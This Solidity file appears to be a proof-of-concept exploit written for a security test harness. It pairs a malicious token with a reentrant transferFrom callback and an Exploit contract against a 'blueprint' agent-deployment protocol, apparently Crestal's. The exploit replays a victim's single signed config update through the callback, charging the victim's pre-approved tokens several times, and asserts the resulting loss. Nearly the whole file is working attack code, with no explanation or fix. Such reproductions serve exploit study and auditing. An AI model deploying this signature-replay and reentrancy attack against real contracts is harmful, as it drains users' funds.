// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract CallbackToken_456_L11_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    address public blueprint;
    bytes public callbackData;
    uint256 public maxDepth;
    uint256 public depth;
    bool public callbackEnabled;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        emit Transfer(address(0), to, amount);
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        emit Transfer(msg.sender, to, amount);
        return true;
    }

    function setCallback(address _blueprint, bytes calldata _data, uint256 _maxDepth) external {
        blueprint = _blueprint;
        callbackData = _data;
        maxDepth = _maxDepth;
        callbackEnabled = true;
        depth = 0;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");

        if (callbackEnabled && depth < maxDepth) {
            depth++;
            (bool ok,) = blueprint.call(callbackData);
            require(ok, "callback failed");
        }

        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;
        emit Transfer(from, to, amount);
        return true;
    }
}

contract Exploit_456_L11_r1 is ExhibitHarness {
    CallbackToken_456_L11_r1 internal cbToken;
    address internal victim;
    address internal attacker;

    bytes32 internal reqId;
    string internal constant CONFIG = "updated-config";
    string internal constant SERVER = "app.crestal.network";
    uint256 internal constant COST = 100e18;

    function exploit() internal override {
        uint256 pk = 0xA11CE;
        victim = vm.addr(pk);
        attacker = address(0xB0B);
        cbToken = new CallbackToken_456_L11_r1();

        _setupProtocol();
        _setupVictim(pk);
        _register();
        _legitUpdate(pk);
        _attack(pk);

        assertEq(cbToken.balanceOf(victim), 500e18, "victim loss mismatch");
    }

    function _setupProtocol() internal {
        blueprint.addPaymentAddress(address(cbToken));
        blueprint.setCreateAgentTokenCost(address(cbToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(cbToken), COST);
    }

    function _setupVictim(uint256 pk) internal {
        cbToken.mint(victim, 1000e18);

        vm.prank(victim);
        cbToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            projectId,
            "proposal",
            workerAddress,
            "server",
            address(cbToken)
        );
    }

    function _register() internal {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(cbToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);
    }

    function _sign(uint256 pk) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _legitUpdate(uint256 pk) internal {
        bytes memory sig = _sign(pk);
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(cbToken), projectId, reqId, CONFIG, sig
        );
    }

    function _attack(uint256 pk) internal {
        bytes memory sig = _sign(pk);
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)")),
            address(cbToken),
            projectId,
            reqId,
            CONFIG,
            sig
        );

        cbToken.setCallback(address(blueprint), data, 3);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(cbToken), projectId, reqId, CONFIG, sig
        );
    }
}
